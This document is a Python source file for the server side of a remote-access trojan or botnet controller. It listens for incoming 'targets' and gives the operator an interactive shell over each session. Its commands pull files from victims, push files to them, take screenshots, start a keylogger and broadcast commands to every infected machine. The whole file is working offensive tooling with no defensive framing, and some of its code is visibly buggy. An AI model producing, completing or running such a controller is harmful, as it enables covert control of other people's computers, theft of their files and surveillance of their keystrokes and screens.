#!/usr/bin/python

import socket
import json
import os
import base64
import threading

count = 0
def send_to_all(target,data):
    jsondata = json.dumps(data)
    target.send(jsondata.encode())

def shell(target, ip):

    def reliable_send(data):
        jsondata = json.dumps(data)
        target.send(jsondata.encode())

    def reliable_recv():
        data = ""
        while True:
            try:
                data = data + target.recv(1024).decode().rstrip()
                return json.loads(data)
            except ValueError:
                continue

    global count
    while True:
        command = input("[*] Shell#~%s " % str(ip))
        reliable_send(command)
        if command == "q":
            break

        elif command == "exit":
            target.close()
            targets.remove(target)
            ips.remove(ip)
            break

        elif command[:2] == "cd" and len(command) > 1:
            continue

        elif command[:8] == "download":
            with open(command[9:], "wb") as file:
                file_data = reliable_recv()
                file.write(base64.b64decode(file_data))

        elif command[:6] == "upload":
            try:
                with open(command[7:], "rb") as fin:
                    reliable_send(base64.b64decode(fin.read()))
            except:
                failed = "[!!] Fail to upload file"
                reliable_send(base64.b64decode(failed))

        elif command[:10] == "screenshot":
            with open("screenshot%d" % count, "wb") as screen:
                img = reliable_recv()
                img_decoded = base64.b64decode(img)
                if img_decoded[:4] == "[!!]":
                    print(img_decoded)
                else:
                    screen.write(img_decoded)
                    count += 1

        elif command[:12] == "keylog_start":
            continue

        else:
            result = reliable_recv()
            print(result)


def server():
    global clients
    while True:
        if stop_threads :
            break
        s.settimeout(1)
        try:
            target, ip = s.accept()
            targets.target.append(target)
            ips.append(ip)
            print(str(targets[clients]) + " ... " + str(ips[clients]) + " connected")
            clients += 1
        except:
            pass


global S
ips = []
targets = []
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("192.168.1.55", 54321))
s.listen(5)

clients = 0
stop_threads = False

print("[*] Waiting for incoming connections ...")

t = threading.Thread(target=server)
t.start()

while True:
    command = input("[*] Center: ")
    if command == "targets":
        count = 0
        for ip in ips:
            print("Session " + str(count) + " <--> " + str(ip))
            count += 1
    elif command[:7] == "session":
        try:
            num = int(command[8:])
            tarnum = targets[num]
            tarip = ips[num]
            shell(tarnum, tarip)

        except:
            print("[!!] Invalid session")
    elif command == "exit":
        for target in targets:
            target.close()
        s.close()
        stop_threads = True
        t.join()
        break
    elif command[:7] == "sendall":
        length_of_targets = len(targets)
        i = 0
        try:
            while i < length_of_targets:
                tarnumber = targets[i]
                print(tarnumber)
                send_to_all(tarnumber, command)
                i += 1
        except:
            print("[!!] Failed to send command to all targets")
    else:
        print("[!!] Unknown command")